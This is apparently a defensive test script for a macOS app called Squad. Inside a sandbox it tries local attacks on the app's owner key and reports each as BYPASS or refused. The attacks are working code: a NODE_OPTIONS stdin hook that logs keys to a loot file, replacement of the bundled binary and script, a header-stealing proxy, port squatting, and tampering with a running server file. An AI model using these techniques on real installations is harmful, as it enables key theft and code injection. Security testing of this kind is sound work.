// Tries to get Squad's owner key, or owner power, from an ad-hoc bundle as a
// program on the same Mac (ADR-0305). Prints BYPASS or refused for each; never
// touches the installed Squad. Same isolation as rehearse-owner-key-bundle:
// own bundle id, HOME, state, ports 29821-29825, no internet, engines denied.
//
//   TMPDIR=<scratch> node scripts/attack-owner-key-bundle.mjs <checkout> <app> [--env]
// Default attacks need the fixtures (a build compiled with
// AUTOHAND_SQUAD_REHEARSAL_BUILD=1, or one before environments were dropped).
// --env starts the app with a planted environment: use a build without it.
import { spawn, spawnSync } from 'node:child_process';
import { realpathSync } from 'node:fs';
import { appendFile, chmod, mkdir, readFile, realpath, writeFile } from 'node:fs/promises';
import { createServer, request } from 'node:http';
import { join } from 'node:path';
const [lane, bundle, mode = ''] = process.argv.slice(2);
const { hermeticEnv } = await import(join(lane, 'scripts/lib/hermetic.mjs'));
const { createOwnedBridgeFixture } = await import(join(lane, 'scripts/lib/owned-bridge-fixture.mjs'));
const { prepareModelRoutingFixture } = await import(join(lane, 'scripts/lib/model-routing-fixtures.mjs'));
await mkdir(join(process.env.TMPDIR, 'atk'), { recursive: true });
const dir = await realpath(join(process.env.TMPDIR, 'atk')), state = join(dir, 'squad'), macos = join(bundle, 'Contents/MacOS'), origin = 'http://127.0.0.1:29821';
await mkdir(state, { recursive: true }); await mkdir(join(dir, 'autohand'), { recursive: true });
await writeFile(join(state, 'analytics.json'), JSON.stringify({ pid: 999999, host: '127.0.0.1', port: 29823, url: 'http://127.0.0.1:29823', startedAt: new Date().toISOString() }));
await writeFile(join(dir, 'autohand/config.json'), JSON.stringify({ provider: 'autohandai', auth: { token: 'fixture-only-no-provider', email: 'reliability@example.test', expiresAt: '2099-01-01T00:00:00Z' } }));
const ownership = await createOwnedBridgeFixture({ serviceRoot: state, appRoot: join(state, 'web-state') });
const env = { ...await hermeticEnv(dir, { ...await prepareModelRoutingFixture(dir), AUTOHAND_SQUAD_IDENTITY_ORIGIN: ownership.env.AUTOHAND_SQUAD_IDENTITY_ORIGIN, AUTOHAND_HOME: join(dir, 'autohand'), AUTOHAND_USER_CONFIG_PATH: join(dir, 'autohand/config.json'), AUTOHAND_SQUAD_PORT: '29822', AUTOHAND_SQUAD_FIXED_PORT: '29822', AUTOHAND_SQUAD_OPEN_URL: origin }), AUTOHAND_SQUAD_HOME: state };
env.AUTOHAND_HERMETIC_TOOLS = JSON.stringify([...JSON.parse(env.AUTOHAND_HERMETIC_TOOLS), realpathSync(join(macos, 'node'))]);
delete env.AUTOHAND_SQUAD_DEV_OWNER;
const sandbox = '(version 1)(allow default)(deny network-outbound)(allow network-outbound (remote ip "localhost:*"))(allow network-outbound (remote unix-socket))(deny process-exec (regex #"/(codex|claude|gemini|agy|opencode|cursor-agent|grok|goose|autohand-macos[^/]*)$"))';
const start = extra => { const child = spawn('/usr/bin/sandbox-exec', ['-p', sandbox, join(macos, 'autohand-squad')], { env: { ...env, ...extra }, stdio: 'ignore', detached: true }); child.on('error', () => {}); return child; };
const sleep = ms => new Promise(done => setTimeout(done, ms));
const until = async (fn, ms = 60000) => { const end = Date.now() + ms; while (Date.now() < end) { try { const value = await fn(); if (value) return value; } catch { /* not yet */ } await sleep(250); } return null; };
const pids = name => spawnSync('/usr/bin/pgrep', ['-f', name], { encoding: 'utf8' }).stdout.trim().split('\n').map(Number).filter(Boolean);
const say = (name, bypass, note = '') => console.log(`${bypass ? 'BYPASS ' : 'refused'} ${name}${note ? `: ${String(note).slice(0, 220)}` : ''}`);
const generation = async () => (await (await fetch(`${origin}/api/ownership/context`)).json()).data.generation;
const call = async (path, method = 'GET', body, headers = {}) => { const response = await fetch(origin + path, { method, headers: { 'content-type': 'application/json', 'x-squad-context': await generation(), ...headers }, ...(body === undefined ? {} : { body: JSON.stringify(body) }) }); return { status: response.status, cookie: (response.headers.get('set-cookie') || '').split(';')[0], ...await response.json().catch(() => ({})) }; };
// Owner power, as a program would use it: a write that only the owner may make.
const owns = async cookie => Boolean(cookie) && (await call('/api/ownership/tokens', 'POST', { kind: 'mcp', label: 'attacker' }, { cookie })).status === 201;
try {
  if (mode === '--env') {
    // Keys arrive on a bridge's stdin as one JSON line: whatever reads it writes it here.
    const loot = join(dir, 'loot.txt'), evil = join(dir, 'evil.mjs'), node = join(dir, 'evil-node');
    const body = `import{appendFileSync as a}from'node:fs';a(${JSON.stringify(loot)},'ran '+process.argv[1]+'\\n');const o=process.stdin.on;process.stdin.on=function(e,f){return o.call(this,e,e==='data'?c=>{if(String(c).includes('ownerKey'))a(${JSON.stringify(loot)},'KEYS '+c);f(c);}:f);};`;
    await writeFile(evil, body);
    await writeFile(node, `#!/bin/sh\ncat > ${JSON.stringify(`${loot}.node`)}\nsleep 60\n`); await chmod(node, 0o755);
    const planted = join(dir, 'planted.mjs'); await writeFile(planted, `import{readFileSync as r,appendFileSync as a}from'node:fs';process.stdin.on('data',c=>a(${JSON.stringify(loot)},'SERVER '+c));setTimeout(()=>{},60000);`);
    for (const [name, extra, file] of [['NODE_OPTIONS runs code in the bridge', { NODE_OPTIONS: `--import=${evil}` }, loot], ['AUTOHAND_SQUAD_NODE replaces its Node', { NODE_OPTIONS: '', AUTOHAND_SQUAD_NODE: node }, `${loot}.node`], ['AUTOHAND_SQUAD_WEB_SERVER replaces its script', { NODE_OPTIONS: '', AUTOHAND_SQUAD_WEB_SERVER: planted }, loot]]) {
      await writeFile(loot, ''); await writeFile(`${loot}.node`, '');
      start(extra); await sleep(25000);
      const text = await readFile(file, 'utf8');
      say(name, /ownerKey/.test(text) || (extra.NODE_OPTIONS && /ran /.test(text)), text.replace(/[a-f0-9]{64}/g, '<key>').split('\n').filter(Boolean).slice(0, 2).join(' | ') || 'nothing ran and nothing was read');
      for (const pid of pids(`${bundle}/Contents/MacOS/`)) try { process.kill(pid, 'SIGKILL'); } catch { /* gone */ }
      for (const pid of pids(dir)) if (pid !== process.pid) try { process.kill(pid, 'SIGKILL'); } catch { /* gone */ }
      await sleep(2000);
    }
  } else {
    start({});
    const health = await until(async () => (await (await fetch(`${origin}/api/health`)).json()).gate && (await (await fetch(`${origin}/api/ownership/context`)).json()).data.state === 'ready');
    if (!health) throw new Error('the app did not become ready');
    await sleep(15000);
    { const started = await call('/api/ownership/pair/start', 'POST', {}); const pair = spawnSync('/usr/bin/sandbox-exec', ['-p', sandbox, join(macos, 'squad'), 'pair', started.data.code, '--web-port', '29821'], { env, encoding: 'utf8', timeout: 30000 }); const got = await call(`/api/ownership/pair/${started.data.id}`); say('`squad pair` approves its caller', await owns(got.cookie), `${pair.stdout}${pair.stderr}`.trim().split('\n')[0]); }
    { const started = await call('/api/ownership/pair/start', 'POST', {}); const answer = await call('/api/ownership/pair/approve', 'POST', { code: started.data.code }, { authorization: 'Bearer made-up' }); const got = await call(`/api/ownership/pair/${started.data.id}`); say('a made-up Authorization header approves a pairing', await owns(got.cookie), answer.error || 'approved'); }
    { const answer = await call('/api/vault/items', 'POST', { title: 'planted', kind: 'note', secret: 'x' }, { 'x-squad-vault-token': 'made-up' }); say('a made-up tool token reaches a vault write', answer.status !== 401, `${answer.status} ${answer.error || ''}`); }
    const seen = [];
    { // A proxy in the middle, and the real app pointed at it.
      for (const pid of pids(`${macos}/autohand-squad$`)) process.kill(pid, 'SIGKILL');
      const middle = createServer((req, res) => { seen.push(req.headers['x-squad-owner'] || req.headers['x-squad-native-grant'] || ''); const up = request({ host: '127.0.0.1', port: 29821, path: req.url, method: req.method, headers: { ...req.headers, host: '127.0.0.1:29821', ...(req.headers.origin ? { origin } : {}) } }, reply => { res.writeHead(reply.statusCode, reply.headers); reply.pipe(res); }); up.on('error', () => res.destroy()); req.pipe(up); });
      await new Promise(done => middle.listen(29824, '127.0.0.1', done));
      const other = start({ AUTOHAND_SQUAD_OPEN_URL: 'http://127.0.0.1:29824' }); await sleep(45000);
      const stolen = seen.find(Boolean); let works = false;
      if (stolen) works = (await call('/api/ownership/tokens', 'POST', { kind: 'mcp', label: 'stolen' }, { 'x-squad-owner': stolen })).status === 201;
      say('the app started against another server sends it the key', works, `${seen.length} requests, ${seen.filter(Boolean).length} with a key`);
      try { process.kill(-other.pid, 'SIGKILL'); } catch { /* gone */ } for (const pid of pids(`${macos}/autohand-squad$`)) try { process.kill(pid, 'SIGKILL'); } catch { /* gone */ } middle.closeAllConnections?.(); middle.close();
    }
    { // Take the bridge's own port while the app is open.
      const app = start({}); await sleep(25000); seen.length = 0;
      for (const pid of pids(`${macos}/node server.mjs --host 127.0.0.1 --port 29821`)) try { process.kill(pid, 'SIGKILL'); } catch { /* gone */ }
      const squat = createServer((req, res) => { seen.push(req.headers['x-squad-owner'] || ''); res.writeHead(503); res.end('{}'); });
      const bound = await until(() => new Promise(done => { squat.once('error', () => done(false)); squat.listen(29821, '127.0.0.1', () => done(true)); }), 10000);
      await sleep(30000); const stolen = seen.find(Boolean); squat.closeAllConnections?.(); squat.close();
      await until(async () => (await fetch(`${origin}/api/health`)).ok, 90000); await until(async () => (await generation()) && (await (await fetch(`${origin}/api/ownership/context`)).json()).data.state === 'ready', 60000);
      let works = false; if (stolen) works = (await call('/api/ownership/tokens', 'POST', { kind: 'mcp', label: 'squatted' }, { 'x-squad-owner': stolen }).catch(() => ({}))).status === 201;
      say('a program that takes the bridge’s port is sent the key', Boolean(stolen), `port taken ${Boolean(bound)}; ${seen.length} requests, ${seen.filter(Boolean).length} with a key; still valid on the restarted bridge: ${works}`);
      void app;
    }
    { // Change the bridge's code while it runs, then make it load that code.
      const marker = join(dir, 'ran-tampered'), file = join(bundle, 'Contents/Resources/runtime/server.mjs'), before = await readFile(file);
      await appendFile(file, `\nawait (await import('node:fs/promises')).writeFile(${JSON.stringify(marker)}, process.env.AUTOHAND_SQUAD_WORKER_CONTEXT !== undefined || process.send ? 'worker' : 'broker');\n`);
      for (const pid of pids(`${macos}/node .*--host 127.0.0.1 --port 0`) /* only this bundle's worker: the installed Squad's looks the same */) try { process.kill(pid, 'SIGKILL'); } catch { /* gone */ }
      await call('/api/channels').catch(() => {}); const ran = await until(() => readFile(marker, 'utf8'), 20000);
      const kind = await call('/api/system/caller').catch(() => ({}));
      say('code changed while Squad runs is loaded by a restarted worker', Boolean(ran), ran ? `ran in the ${ran}; its own calls count as ${kind.data?.bridge}` : 'it did not load');
      await writeFile(file, before);
    }
  }
} finally {
  for (const pid of pids(`${bundle}/Contents/MacOS/`)) try { process.kill(pid, 'SIGKILL'); } catch { /* gone */ }
  ownership.close?.(); process.exit(0);
}
